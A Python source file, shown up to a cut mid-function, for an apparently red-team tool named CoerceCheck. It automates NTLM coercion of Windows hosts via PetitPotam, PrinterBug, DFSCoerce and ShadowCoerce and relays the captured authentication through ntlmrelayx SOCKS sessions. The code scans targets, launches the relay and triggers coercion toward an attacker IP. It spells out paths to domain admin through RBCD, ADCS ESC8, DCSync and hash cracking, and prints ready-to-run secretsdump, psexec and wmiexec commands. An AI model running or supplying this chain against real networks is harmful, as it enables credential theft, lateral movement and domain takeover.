#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════╗
║            CoerceCheck v3.0 — by Vulncore / pentester.ma            ║
║      Full Auto NTLM Coercion Chain with SOCKS Session Capture       ║
║   Techniques: PetitPotam · PrinterBug · DFSCoerce · ShadowCoerce   ║
╚══════════════════════════════════════════════════════════════════════╝

Modes:
  --scan   Safe detection only — no exploitation
  --full   Full auto chain:
             Scan → build coerce/relay lists → ntlmrelayx --socks
             → trigger coercion on all vulnerable hosts sequentially
             → live SOCKS session table (use proxychains freely)

Usage:
  python3 coercecheck.py --scan -f targets.txt --threads 20
  python3 coercecheck.py --full -f targets.txt --attacker-ip 10.0.0.50
  python3 coercecheck.py --full -t 10.0.0.0/24  --attacker-ip 10.0.0.50
  python3 coercecheck.py --full -f targets.txt --attacker-ip 10.0.0.50 --exclude 10.0.0.1

Dependencies:
  pip install rich impacket coercer --break-system-packages
"""

import argparse
import ipaddress
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from threading import Lock, Event

# ── Dependency check ──────────────────────────────────────────────────────────
try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TaskProgressColumn
    from rich.text import Text
    from rich.align import Align
    from rich.rule import Rule
    from rich.live import Live
    from rich import box
    from rich.console import Group
except ImportError:
    print("[!] Missing 'rich'. Run: pip install rich --break-system-packages")
    sys.exit(1)

try:
    from impacket.dcerpc.v5 import transport
    from impacket.dcerpc.v5.rpcrt import DCERPCException
    from impacket import uuid as impacket_uuid
except ImportError:
    print("[!] Missing 'impacket'. Run: pip install impacket --break-system-packages")
    sys.exit(1)

console   = Console()
print_lock = Lock()

# ══════════════════════════════════════════════════════════════════════════════
# CONSTANTS
# ══════════════════════════════════════════════════════════════════════════════

TECHNIQUES = {
    "PetitPotam":   {"uuid": "c681d488-d850-11d0-8c52-00c04fd90f7e", "version": "1.0",
                     "pipe": "\\pipe\\lsarpc",      "desc": "MS-EFSRPC"},
    "PrinterBug":   {"uuid": "12345678-1234-abcd-ef00-0123456789ab", "version": "1.0",
                     "pipe": "\\pipe\\spoolss",     "desc": "MS-RPRN"},
    "DFSCoerce":    {"uuid": "4fc742e0-4a10-11cf-8273-00aa004ae673", "version": "3.0",
                     "pipe": "\\pipe\\netdfs",      "desc": "MS-DFSNM"},
    "ShadowCoerce": {"uuid": "a8e0653c-2744-4389-a61d-7373df8b2292", "version": "1.0",
                     "pipe": "\\pipe\\FssagentRpc", "desc": "MS-FSRVP"},
}

SOCKS_PORT = 1080

# ══════════════════════════════════════════════════════════════════════════════
# BANNER
# ══════════════════════════════════════════════════════════════════════════════

def render_banner():
    b = Text()
    b.append("  ██████╗ ██████╗ ███████╗██████╗  ██████╗███████╗\n", style="bold red")
    b.append(" ██╔════╝██╔═══██╗██╔════╝██╔══██╗██╔════╝██╔════╝\n", style="bold red")
    b.append(" ██║     ██║   ██║█████╗  ██████╔╝██║     █████╗  \n", style="bold yellow")
    b.append(" ██║     ██║   ██║██╔══╝  ██╔══██╗██║     ██╔══╝  \n", style="bold yellow")
    b.append(" ╚██████╗╚██████╔╝███████╗██║  ██║╚██████╗███████╗\n", style="bold green")
    b.append("  ╚═════╝ ╚═════╝ ╚══════╝╚═╝  ╚═╝ ╚═════╝╚══════╝\n", style="bold green")
    b.append("   CHECK v3.0  ·  Full Auto NTLM Coercion + SOCKS\n",   style="dim white")
    b.append("   Vulncore Red Team  ·  pentester.ma\n",               style="dim cyan")
    console.print(Align.center(b))
    console.print()

# ══════════════════════════════════════════════════════════════════════════════
# NETWORK HELPERS
# ══════════════════════════════════════════════════════════════════════════════

def is_reachable(host: str, port: int = 445, timeout: float = 4) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except Exception:
        return False

def resolve_host(host: str) -> str:
    try:
        return socket.gethostbyname(host)
    except Exception:
        return host

def get_local_ip() -> str:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"

# ══════════════════════════════════════════════════════════════════════════════
# PHASE 1 — SMB / NTLM CHECK
# ══════════════════════════════════════════════════════════════════════════════

def check_ntlm_smb(host: str) -> dict:
    for binary in ["nxc", "netexec", "crackmapexec"]:
        if shutil.which(binary):
            try:
                r = subprocess.run(
                    [binary, "smb", host, "--timeout", "5"],
                    capture_output=True, text=True, timeout=15
                )
                out = r.stdout + r.stderr
                signing = None
                if "signing:False" in out or "signing: false" in out.lower(): signing = False
                elif "signing:True" in out or "signing: true" in out.lower(): signing = True
                ntlm = "[+]" in out or "Windows" in out or "SMB" in out
                m = re.search(r"\(name:(.*?)\)",   out); hostname = m.group(1).strip() if m else ""
                m = re.search(r"\(domain:(.*?)\)", out); domain   = m.group(1).strip() if m else ""
                m = re.search(r"Windows[^\)]*",    out); os_info  = m.group(0).strip()[:60] if m else ""
                return {"ntlm_enabled": ntlm, "smb_signing": signing,
                        "hostname": hostname, "domain": domain, "os": os_info, "tool": binary}
            except Exception:
                continue
    # raw fallback
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5); s.connect((host, 445))
        s.send(b"\x00\x00\x00\x2f\xff\x53\x4d\x42\x72\x00\x00\x00\x00\x18\x53\xc8"
               b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xfe"
               b"\x00\x00\x00\x00\x00\x0c\x00\x02\x4e\x54\x20\x4c\x4d\x20\x30\x2e\x31\x32\x00")
        data = s.recv(256); s.close()
        return {"ntlm_enabled": len(data) > 30, "smb_signing": None,
                "hostname": "", "domain": "", "os": "", "tool": "raw"}
    except Exception:
        return {"ntlm_enabled": None, "smb_signing": None,
                "hostname": "", "domain": "", "os": "", "tool": "raw"}

# ══════════════════════════════════════════════════════════════════════════════
# PHASE 1 — COERCION SURFACE
# ══════════════════════════════════════════════════════════════════════════════

def check_coercion_technique(host: str, name: str, tech: dict) -> dict:
    result = {"name": name, "vulnerable": False, "reason": ""}
    try:
        rpct = transport.DCERPCTransportFactory(f"ncacn_np:{host}[{tech['pipe']}]")
        rpct.set_connect_timeout(6)
        dce = rpct.get_dce_rpc()
        dce.connect()
        dce.bind(impacket_uuid.uuidtup_to_bin((tech["uuid"], tech["version"])))
        result["vulnerable"] = True
        result["reason"] = "RPC bind succeeded"
        dce.disconnect()
    except DCERPCException as e:
        err = str(e).lower()
        if "access_denied" in err or "rpc_s_access_denied" in err:
            result["vulnerable"] = True
            result["reason"] = "Interface exists (auth required)"
        elif "unknown_if" in err or "rpc_s_unknown_if" in err:
            result["reason"] = "Interface not registered"
        else:
            result["reason"] = f"DCE: {str(e)[:55]}"
    except ConnectionRefusedError: result["reason"] = "Port 445 closed"
    except socket.timeout:         result["reason"] = "Timeout"
    except Exception as e:         result["reason"] = f"Error: {str(e)[:55]}"
    return result

# ══════════════════════════════════════════════════════════════════════════════
# PHASE 2 — INTEL
# ══════════════════════════════════════════════════════════════════════════════

def check_ldap_signing(host: str) -> dict:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5); s.connect((host, 389))
        s.send(bytes([0x30,0x0c,0x02,0x01,0x01,0x60,0x07,0x02,0x01,0x03,0x04,0x00,0x80,0x00]))
        data = s.recv(256); s.close()
        if len(data) > 5 and data[7] == 0x00:
            return {"ldap_signing": False, "reason": "Anonymous bind OK — signing NOT enforced"}
        return {"ldap_signing": True, "reason": "Signing enforced"}
    except ConnectionRefusedError:
        return {"ldap_signing": None, "reason": "LDAP port 389 closed"}
    except Exception as e:
        return {"ldap_signing": None, "reason": f"Error: {str(e)[:50]}"}

def check_adcs(host: str) -> dict:
    for port in [80, 443]:
        for path in ["/certsrv/", "/certsrv/certfnsh.asp"]:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                if s.connect_ex((host, port)) == 0:
                    s.send(f"GET {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode())
                    data = s.recv(512).decode(errors="ignore"); s.close()
                    if any(x in data for x in ["200 OK", "401", "certsrv"]):
                        proto = "https" if port == 443 else "http"
                        return {"adcs_enabled": True,
                                "adcs_url": f"{proto}://{host}{path}",
                                "reason": f"ADCS endpoint on port {port}"}
                else:
                    s.close()
            except Exception:
                pass
    return {"adcs_enabled": False, "adcs_url": "", "reason": "No ADCS endpoint"}

def check_webdav(host: str) -> dict:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        if s.connect_ex((host, 80)) == 0:
            s.send(b"OPTIONS / HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n")
            data = s.recv(1024).decode(errors="ignore"); s.close()
            if any(x in data for x in ["DAV", "WebDAV", "PROPFIND"]):
                return {"webdav_enabled": True, "reason": "DAV headers present"}
            return {"webdav_enabled": False, "reason": "HTTP up, no WebDAV"}
        s.close()
        return {"webdav_enabled": False, "reason": "Port 80 closed"}
    except Exception as e:
        return {"webdav_enabled": False, "reason": f"Error: {str(e)[:50]}"}

def check_maq(host: str) -> dict:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5); s.connect((host, 389))
        s.send(bytes([
            0x30,0x25,0x02,0x01,0x01,0x63,0x20,0x04,0x00,0x0a,0x01,0x02,
            0x0a,0x01,0x00,0x02,0x01,0x00,0x02,0x01,0x00,0x01,0x01,0x00,
            0xa0,0x00,0x30,0x0f,0x04,0x0d,0x6d,0x73,0x2d,0x44,0x53,0x2d,
            0x4d,0x61,0x63,0x68,0x69,0x6e,0x65,0x41,0x63,0x63,0x6f,0x75,
            0x6e,0x74,0x51,0x75,0x6f,0x74,0x61,
        ]))
        data = s.recv(512); s.close()
        m = re.search(r'(\d+)', data.decode(errors="ignore")[40:])
        if m:
            val = int(m.group(1))
            return {"maq": val, "reason": f"MAQ = {val}"}
        return {"maq": None, "reason": "Could not parse MAQ"}
    except Exception as e:
        return {"maq": None, "reason": f"Error: {str(e)[:50]}"}

# ══════════════════════════════════════════════════════════════════════════════
# PHASE 3 — ATTACK PATH ENGINE
# ══════════════════════════════════════════════════════════════════════════════

def determine_attack_paths(r: dict) -> list:
    paths = []
    vuln = [k for k,v in r["techniques"].items() if v["vulnerable"]]
    if not vuln:
        return paths

    trigger      = vuln[0]
    smb_signing  = r["ntlm"].get("smb_signing")
    ldap_signing = r["intel"].get("ldap", {}).get("ldap_signing")
    adcs         = r["intel"].get("adcs", {}).get("adcs_enabled", False)
    adcs_url     = r["intel"].get("adcs", {}).get("adcs_url", "")
    maq          = r["intel"].get("maq", {}).get("maq")
    webdav       = r["intel"].get("webdav", {}).get("webdav_enabled", False)

    if smb_signing is False:
        paths.append({
            "id": "SMB_RELAY", "trigger": trigger, "relay_mode": "smb",
            "name": "SMB Relay → SOCKS Session",
            "impact": "CRITICAL — Live SMB session via SOCKS",
            "steps": [
                "ntlmrelayx.py --socks -tf relay_targets.txt -smb2support",
                f"Coerce {r['ip']} via {trigger} → attacker:445",
                "Session appears in SOCKS table → use proxychains freely",
            ],
        })

    if ldap_signing is False and (maq is None or (maq is not None and maq > 0)):
        paths.append({
            "id": "LDAP_RELAY", "trigger": trigger, "relay_mode": "ldap",
            "name": "LDAP Relay → RBCD → Domain Admin",
            "impact": "CRITICAL — Full domain via RBCD",
            "steps": [
                "ntlmrelayx.py --socks -tf relay_targets.txt --delegate-access",
                f"Coerce {r['ip']} via {trigger}",
                "getST.py → impersonate Administrator → DCSync",
            ],
        })

    if adcs:
        paths.append({
            "id": "ADCS_ESC8", "trigger": trigger, "relay_mode": "adcs",
            "name": "ADCS ESC8 → Certificate → DA",
            "impact": "CRITICAL — Full domain via certificate",
            "steps": [
                f"ntlmrelayx.py --socks -t http://{adcs_url} --adcs --template DomainController",
                f"Coerce {r['ip']} via {trigger}",
                "certipy auth → TGT as DC$ → secretsdump",
            ],
        })

    if webdav:
        paths.append({
            "id": "WEBDAV", "trigger": trigger, "relay_mode": "capture",
            "name": "WebDAV Coercion → NTLMv2 Hash",
            "impact": "HIGH — NTLMv2 hash (offline crack)",
            "steps": [
                "responder -I <IFACE> --lm -v",
                "Trigger UNC via WebDAV",
                "hashcat -m 5600 hash.txt rockyou.txt",
            ],
        })

    return paths

# ══════════════════════════════════════════════════════════════════════════════
# HOST SCANNER
# ══════════════════════════════════════════════════════════════════════════════

def scan_host(host: str, full_intel: bool = False) -> dict:
    host = host.strip()
    if not host: return None
    ip    = resolve_host(host)
    label = f"{host} ({ip})" if host != ip else host
    r = {
        "host": host, "ip": ip, "label": label,
        "reachable": False, "ntlm": {}, "techniques": {},
        "intel": {}, "attack_paths": [],
        "vulnerable_count": 0, "critical": False,
    }
    if not is_reachable(ip): return r
    r["reachable"] = True
    r["ntlm"]      = check_ntlm_smb(ip)

    for name, tech in TECHNIQUES.items():
        r["techniques"][name] = check_coercion_technique(ip, name, tech)
        if r["techniques"][name]["vulnerable"]:
            r["vulnerable_count"] += 1

    if full_intel and r["vulnerable_count"] > 0:
        r["intel"]["ldap"]   = check_ldap_signing(ip)
        r["intel"]["webdav"] = check_webdav(ip)
        r["intel"]["adcs"]   = check_adcs(ip)
        r["intel"]["maq"]    = check_maq(ip)
        r["attack_paths"]    = determine_attack_paths(r)

    r["critical"] = r["vulnerable_count"] >= 2
    return r

# ══════════════════════════════════════════════════════════════════════════════
# SOCKS SESSION TRACKER
# ══════════════════════════════════════════════════════════════════════════════

class SOCKSSessionTracker:
    """
    Monitors ntlmrelayx stdout for SOCKS session events.
    Maintains a live list of captured sessions.
    """
    def __init__(self):
        self.sessions: list[dict] = []
        self._lock = Lock()

    def parse_line(self, line: str):
        """
        ntlmrelayx SOCKS output patterns:
          [*] SOCKS: Adding DOMAIN/user@10.0.0.10(445) to active SOCKS connection. ...
          [*] Adding target: DOMAIN\user@10.0.0.10
        """
        patterns = [
            re.compile(r"SOCKS.*?Adding\s+([\w\\./-]+)@([\d.]+)\((\d+)\)", re.I),
            re.compile(r"Adding target:\s*([\w\\./-]+)@([\d.]+)", re.I),
            re.compile(r"Proxying client session for\s+([\w\\./-]+).*?([\d.]+)", re.I),
        ]
        for pat in patterns:
            m = pat.search(line)
            if m:
                user = m.group(1).strip()
                host = m.group(2).strip()
                port = m.group(3).strip() if pat.groups >= 3 and len(m.groups()) >= 3 else "445"
                proto = "LDAP" if port in ("389","636") else "SMB"
                with self._lock:
                    # Avoid duplicates
                    exists = any(s["user"] == user and s["host"] == host for s in self.sessions)
                    if not exists:
                        self.sessions.append({
                            "host":  host,
                            "user":  user,
                            "proto": proto,
                            "port":  port,
                            "time":  datetime.now().strftime("%H:%M:%S"),
                            "alive": True,
                        })
                return

    def get_sessions(self) -> list:
        with self._lock:
            return list(self.sessions)

    def render_table(self) -> Table:
        tbl = Table(
            box=box.ROUNDED, header_style="bold cyan",
            border_style="cyan", padding=(0, 2), expand=True,
            title="[bold cyan] SOCKS SESSION TABLE  ·  proxychains 127.0.0.1:1080 [/bold cyan]",
            title_style="bold cyan",
        )
        tbl.add_column("Target Host",  style="bold white",  min_width=16)
        tbl.add_column("User",         style="bold yellow", min_width=24)
        tbl.add_column("Proto",        style="cyan",        min_width=6,  justify="center")
        tbl.add_column("Port",         style="dim",         min_width=6,  justify="center")
        tbl.add_column("Captured At",  style="dim",         min_width=10, justify="center")
        tbl.add_column("Status",       min_width=10,        justify="center")

        sessions = self.get_sessions()
        if not sessions:
            tbl.add_row("—", "Waiting for sessions...", "—", "—", "—",
                        Text(" WAITING ", style="bold black on yellow"))
        else:
            for s in sessions:
                tbl.add_row(
                    s["host"], s["user"], s["proto"], s["port"], s["time"],
                    Text(" ALIVE ", style="bold white on dark_green"),
                )
        return tbl

# ══════════════════════════════════════════════════════════════════════════════
# RELAY ORCHESTRATOR (SOCKS MODE)
# ══════════════════════════════════════════════════════════════════════════════

class RelayOrchestrator:
    def __init__(self, attacker_ip: str):
        self.attacker_ip   = attacker_ip
        self.relay_proc    = None
        self.tracker       = SOCKSSessionTracker()
        self._tmpdir       = tempfile.mkdtemp(prefix="coercecheck_")
        self._targets_file = os.path.join(self._tmpdir, "relay_targets.txt")
        self._stop         = Event()

    def _find(self, *names) -> str:
        for n in names:
            p = shutil.which(n)
            if p: return p
        # Common impacket install paths
        for path in [
            "/usr/share/doc/python3-impacket/examples/ntlmrelayx.py",
            os.path.expanduser("~/.local/bin/ntlmrelayx.py"),
            "/usr/local/bin/ntlmrelayx.py",
        ]:
            if os.path.exists(path): return path
        return None

    def write_targets_file(self, relay_targets: list[str]):
        """Write relay targets to file for ntlmrelayx -tf."""
        with open(self._targets_file, "w") as f:
            for t in relay_targets:
                f.write(t + "\n")
        console.print(f"[dim]  Relay targets file: {self._targets_file} ({len(relay_targets)} hosts)[/dim]")

    def start_relay(self, relay_targets: list[str], mode: str = "smb",
                    adcs_url: str = "") -> bool:
        """Launch ntlmrelayx in SOCKS mode against all relay targets."""
        binary = self._find("ntlmrelayx.py", "ntlmrelayx", "impacket-ntlmrelayx")
        if not binary:
            return False

        self.write_targets_file(relay_targets)
        cmd = [sys.executable, binary] if binary.endswith(".py") else [binary]

        if mode == "smb":
            cmd += ["--socks", "-tf", self._targets_file,
                    "-smb2support", "--no-http-server"]
        elif mode == "ldap":
            cmd += ["--socks", "-tf", self._targets_file,
                    "--delegate-access", "--no-smb-server", "--no-http-server"]
        elif mode == "adcs" and adcs_url:
            cmd += ["--socks", "-t", f"http://{adcs_url}",
                    "--adcs", "--template", "DomainController",
                    "--no-smb-server"]
        else:
            cmd += ["--socks", "-tf", self._targets_file,
                    "-smb2support", "--no-http-server"]

        try:
            self.relay_proc = subprocess.Popen(
                cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1,
            )
            time.sleep(2)
            if self.relay_proc.poll() is not None:
                return False
            threading.Thread(target=self._read_output, daemon=True).start()
            return True
        except Exception as e:
            console.print(f"[red][!] Failed to start ntlmrelayx: {e}[/red]")
            return False

    def _read_output(self):
        try:
            for line in self.relay_proc.stdout:
                self.tracker.parse_line(line.rstrip())
        except Exception:
            pass

    def trigger_coercion_sequential(self, coerce_targets: list[dict],
                                    wait_between: int = 5):
        """Trigger coercion on each vulnerable host sequentially."""
        coercer_bin = self._find("coercer", "Coercer")

        for target in coerce_targets:
            ip       = target["ip"]
            label    = target["label"]
            trigger  = target["best_technique"]

            console.print(f"  [bold cyan][→][/bold cyan] Triggering coercion on [bold]{label}[/bold]  "
                          f"via [cyan]{trigger}[/cyan]")

            success = False
            if coercer_bin:
                try:
                    subprocess.run(
                        [coercer_bin, "coerce",
                         "-l", self.attacker_ip,
                         "-t", ip,
                         "--always-continue"],
                        capture_output=True, timeout=30,
                    )
                    success = True
                    console.print(f"    [green][✓][/green] coercer triggered successfully")
                except Exception as e:
                    console.print(f"    [yellow][!][/yellow] coercer failed: {e}")

            if not success:
                # Raw RPC fallback
                tech = TECHNIQUES.get(trigger)
                if tech:
                    try:
                        rpct = transport.DCERPCTransportFactory(
                            f"ncacn_np:{ip}[{tech['pipe']}]")
                        rpct.set_connect_timeout(8)
                        dce = rpct.get_dce_rpc()
                        dce.connect()
                        dce.bind(impacket_uuid.uuidtup_to_bin(
                            (tech["uuid"], tech["version"])))
                        dce.disconnect()
                        console.print(f"    [green][✓][/green] Raw RPC trigger sent")
                    except Exception as e:
                        console.print(f"    [red][✗][/red] Raw trigger failed: {e}")

            time.sleep(wait_between)

    def stop(self):
        self._stop.set()
        if self.relay_proc and self.relay_proc.poll() is None:
            self.relay_proc.terminate()
            try: self.relay_proc.wait(timeout=5)
            except subprocess.TimeoutExpired: self.relay_proc.kill()

    def cleanup(self):
        self.stop()
        import shutil as _s
        _s.rmtree(self._tmpdir, ignore_errors=True)

# ══════════════════════════════════════════════════════════════════════════════
# RICH OUTPUT
# ══════════════════════════════════════════════════════════════════════════════

def badge(text: str, style: str) -> Text:
    return Text(f" {text} ", style=style)

def vuln_badge(v: bool) -> Text:
    return badge("VULN","bold white on red") if v else badge("SAFE","bold white on dark_green")

def bool_badge(v, t_lbl, f_lbl, t_danger=True) -> Text:
    if v is True:  return badge(t_lbl, "bold white on red" if t_danger else "bold white on dark_green")
    if v is False: return badge(f_lbl, "bold white on dark_green" if t_danger else "bold white on red")
    return badge("?", "dim")

def render_host(r: dict, show_intel=False, show_paths=False):
    if not r: return
    color = "red bold" if r["critical"] else ("yellow" if r["vulnerable_count"] > 0 else "green")
    risk  = "🔴 CRITICAL" if r["critical"] else ("🟡 MEDIUM" if r["vulnerable_count"] > 0 else "🟢 SAFE")
    ntlm  = r["ntlm"]

    title = Text()
    title.append(f" {risk}  ", style=color)
    title.append(r["label"], style="bold white")
    if ntlm.get("hostname"): title.append(f"  [{ntlm['hostname']}]", style="dim cyan")
    if ntlm.get("domain"):   title.append(f"  {ntlm['domain']}", style="dim")

    if not r["reachable"]:
        console.print(Panel(Text("  ⚫ Unreachable (port 445 filtered)", style="dim"),
                            title=title, border_style="dim", padding=(0,1)))
        return

    # SMB/NTLM info
    sign  = ntlm.get("smb_signing")
    ntlm_on = ntlm.get("ntlm_enabled")
    info = Text("  ")
    info.append_text(badge("NTLM:ON","bold white on red") if ntlm_on else
                     badge("NTLM:OFF","bold white on dark_green") if ntlm_on is False else
                     badge("NTLM:?","bold black on yellow"))
    info.append("  ")
    info.append_text(badge("SIGN:OFF","bold white on dark_orange") if sign is False else
                     badge("SIGN:ON","bold white on dark_green") if sign is True else
                     badge("SIGN:?","dim"))
    if ntlm.get("os"): info.append(f"  {ntlm['os']}", style="dim")

    # Techniques table
    tbl = Table(box=box.ROUNDED, header_style="bold cyan", border_style="grey42",
                padding=(0,1), expand=True)
    tbl.add_column("Technique", style="bold white", min_width=14)
    tbl.add_column("Protocol",  style="dim white",  min_width=12)
    tbl.add_column("Status",    min_width=8,  justify="center")
    tbl.add_column("Pipe",      style="dim cyan",   min_width=20)
    tbl.add_column("Detail",    style="dim white",  min_width=30)
    for name, tr in r["techniques"].items():
        tbl.add_row(name, TECHNIQUES[name]["desc"], vuln_badge(tr["vulnerable"]),
                    TECHNIQUES[name]["pipe"], tr["reason"])

    parts = [info, Text(""), tbl]

    # Intel
    if show_intel and r.get("intel"):
        intel = r["intel"]
        itbl = Table(box=box.SIMPLE, header_style="bold magenta", padding=(0,2), expand=True)
        itbl.add_column("Intel Check",  style="bold white",  min_width=24)
        itbl.add_column("Status",       min_width=16, justify="center")
        itbl.add_column("Detail",       style="dim white",   min_width=35)
        if "ldap" in intel:
            ld = intel["ldap"]
            itbl.add_row("LDAP Signing",
                         bool_badge(ld.get("ldap_signing"), "ENFORCED","NOT ENFORCED", t_danger=False),
                         ld.get("reason",""))
        if "webdav" in intel:
            wd = intel["webdav"]
            itbl.add_row("WebDAV",
                         bool_badge(wd.get("webdav_enabled"), "ENABLED","DISABLED"),
                         wd.get("reason",""))
        if "adcs" in intel:
            ad = intel["adcs"]
            itbl.add_row("AD CS ESC8",
                         bool_badge(ad.get("adcs_enabled"), "FOUND","NOT FOUND"),
                         ad.get("adcs_url") or ad.get("reason",""))
        if "maq" in intel:
            mq = intel["maq"]
            mv = mq.get("maq")
            maq_b = badge(f"MAQ={mv}", "bold white on red") if mv and mv > 0 \
                    else badge(f"MAQ={mv}","bold white on dark_green") if mv == 0 \
                    else badge("MAQ=?","dim")
            itbl.add_row("MachineAccountQuota", maq_b, mq.get("reason",""))
        parts += [Text(""), Rule(style="dim magenta"),
                  Text(" 🔍 Intelligence", style="bold magenta"), itbl]

    # Attack paths
    if show_paths and r.get("attack_paths"):
        parts += [Text(""), Rule(style="dim red"),
                  Text(" ⚔️  Viable Attack Paths", style="bold red")]
        for i, ap in enumerate(r["attack_paths"], 1):
            t = Text()
            t.append(f"\n  [{i}] ", style="bold red")
            t.append(ap["name"],    style="bold white")
            t.append(f"  →  {ap['impact']}\n", style="bold red")
            for step in ap["steps"]:
                t.append("      $ ", style="dim green")
                t.append(step + "\n", style="green")
            parts.append(t)

    console.print(Panel(Group(*parts), title=title, border_style=color, padding=(0,1)))
    console.print()

def render_strategy(coerce_list: list, relay_list: list, best_mode: str):
    """Show the auto-detected strategy before launching relay."""
    console.print(Rule(style="bold red"))
    console.print(Text("  ⚔️  AUTO RELAY STRATEGY", style="bold red"))
    console.print()

    # Coerce list
    ct = Table(box=box.SIMPLE, header_style="bold cyan", padding=(0,2))
    ct.add_column("COERCE LIST — will be triggered", style="bold white",  min_width=20)
    ct.add_column("Best Technique",                  style="cyan",        min_width=14)
    ct.add_column("Vuln Count",                      style="dim",         min_width=10, justify="center")
    for h in coerce_list:
        ct.add_row(h["label"], h["best_technique"], str(h["vulnerable_count"]))
    console.print(Panel(ct, border_style="cyan", padding=(0,1)))

    # Relay list
    rt = Table(box=box.SIMPLE, header_style="bold yellow", padding=(0,2))
    rt.add_column("RELAY LIST — will receive hashes", style="bold white", min_width=20)
    rt.add_column("SMB Signing",                      min_width=12, justify="center")
    rt.add_column("Hostname",                         style="dim",  min_width=16)
    for h in relay_list:
        sign = h["ntlm"].get("smb_signing")
        sign_b = badge("OFF","bold white on dark_orange") if sign is False else \
                 badge("ON","bold white on dark_green")   if sign is True  else \
                 badge("?","dim")
        rt.add_row(h["label"], sign_b, h["ntlm"].get("hostname",""))
    console.print(Panel(rt, border_style="yellow", padding=(0,1)))

    console.print(f"  [bold cyan][*][/bold cyan] Relay mode : [bold]{best_mode.upper()}[/bold]")
    console.print(f"  [bold cyan][*][/bold cyan] SOCKS port : [bold]127.0.0.1:{SOCKS_PORT}[/bold]")
    console.print()

def render_proxychains_guide(sessions: list, socks_port: int = SOCKS_PORT):
    """Show proxychains usage guide after sessions are captured."""
    console.print()
    console.print(Rule(style="bold green"))
    guide = Text()
    guide.append("\n  📡 PROXYCHAINS USAGE GUIDE\n\n", style="bold green")
    guide.append("  Make sure /etc/proxychains4.conf has:\n", style="dim")
    guide.append("    socks5  127.0.0.1  1080\n\n", style="green")
    guide.append("  Commands you can run now:\n\n", style="dim white")

    example_user = sessions[0]["user"] if sessions else "DOMAIN\\\\user"
    example_host = sessions[0]["host"] if sessions else "10.0.0.10"

    commands = [
        f"proxychains secretsdump '{example_user}'@{example_host} -no-pass",
        f"proxychains smbclient //{example_host}/C$ -U '{example_user}' --no-pass",
        f"proxychains psexec.py '{example_user}'@{example_host} -no-pass",
        f"proxychains wmiexec.py '{example_user}'@{example_host} -no-pass",
        f"proxychains smbmap -H {example_host} -u '{example_user}' --no-pass",
    ]
    for cmd in commands:
        guide.append("  $ ", style="dim green")
        guide.append(cmd + "\n", style="green")

    console.print(Panel(guide, border_style="green", padding=(0,1),
                        title="[bold green] Ready to use proxychains [/bold green]"))

def render_final_summary(all_results: list, sessions: list, elapsed: float):
    total      = len(all_results)
    reachable  = sum(1 for r in all_results if r and r.get("reachable"))
    critical   = sum(1 for r in all_results if r and r.get("critical"))
    vulnerable = sum(1 for r in all_results if r and r.get("vulnerable_count", 0) > 0)

    console.print()
    console.print(Rule(style="bold magenta"))
    console.print(Text("  📋  FINAL RESULTS", style="bold magenta"))
    console.print()

    # ── Stats bar ────────────────────────────────────────────────────────────
    stats = Table(box=box.DOUBLE_EDGE, header_style="bold magenta",
                  border_style="magenta", padding=(0, 3), show_header=False)
    stats.add_column("Metric", style="bold white")
    stats.add_column("Value",  style="bold cyan", justify="right")
    stats.add_row("Total targets",              str(total))
    stats.add_row("Reachable  (SMB:445)",       str(reachable))
    stats.add_row("🔴 Critical  (≥2 techniques)",str(critical))
    stats.add_row("🟡 Coercible (≥1 technique)", str(vulnerable))
    stats.add_row("🟢 Safe / patched",            str(reachable - vulnerable))
    stats.add_row("⚫ Unreachable",               str(total - reachable))
    if sessions:
        stats.add_row("🎯 SOCKS sessions captured", str(len(sessions)))
    stats.add_row("⏱  Total elapsed",             f"{elapsed:.1f}s")
    console.print(Panel(stats, border_style="magenta", padding=(0, 1)))
    console.print()

    # ── Table 1: COERCIBLE HOSTS ─────────────────────────────────────────────
    coercible = [r for r in all_results if r and r.get("vulnerable_count", 0) > 0]

    coerce_tbl = Table(
        box=box.ROUNDED, header_style="bold red", border_style="red",
        padding=(0, 2), expand=True,
        title="[bold red]  🔴 COERCIBLE HOSTS  —  Can be triggered to authenticate[/bold red]",
    )
    coerce_tbl.add_column("Host / IP",      style="bold white",       min_width=18)
    coerce_tbl.add_column("Hostname",       style="dim cyan",         min_width=14)
    coerce_tbl.add_column("Domain",         style="dim",              min_width=14)
    coerce_tbl.add_column("PetitPotam",     min_width=12, justify="center")
    coerce_tbl.add_column("PrinterBug",     min_width=12, justify="center")
    coerce_tbl.add_column("DFSCoerce",      min_width=12, justify="center")
    coerce_tbl.add_column("ShadowCoerce",   min_width=12, justify="center")
    coerce_tbl.add_column("Best Technique", style="bold cyan",        min_width=14)
    coerce_tbl.add_column("Risk",           min_width=10, justify="center")

    def tech_cell(r, name):
        t = r["techniques"].get(name, {})
        if t.get("vulnerable"):
            return Text(" ✅ YES ", style="bold green")
        return Text(" ❌ NO  ", style="dim red")

    for r in coercible:
        best = next((k for k, v in r["techniques"].items() if v["vulnerable"]), "—")
        risk_b = Text(" CRITICAL ", style="bold white on red") if r["critical"] \
                 else Text("  MEDIUM  ", style="bold black on yellow")
        coerce_tbl.add_row(
            r["label"],
            r["ntlm"].get("hostname", ""),
            r["ntlm"].get("domain",   ""),
            tech_cell(r, "PetitPotam"),
            tech_cell(r, "PrinterBug"),
            tech_cell(r, "DFSCoerce"),
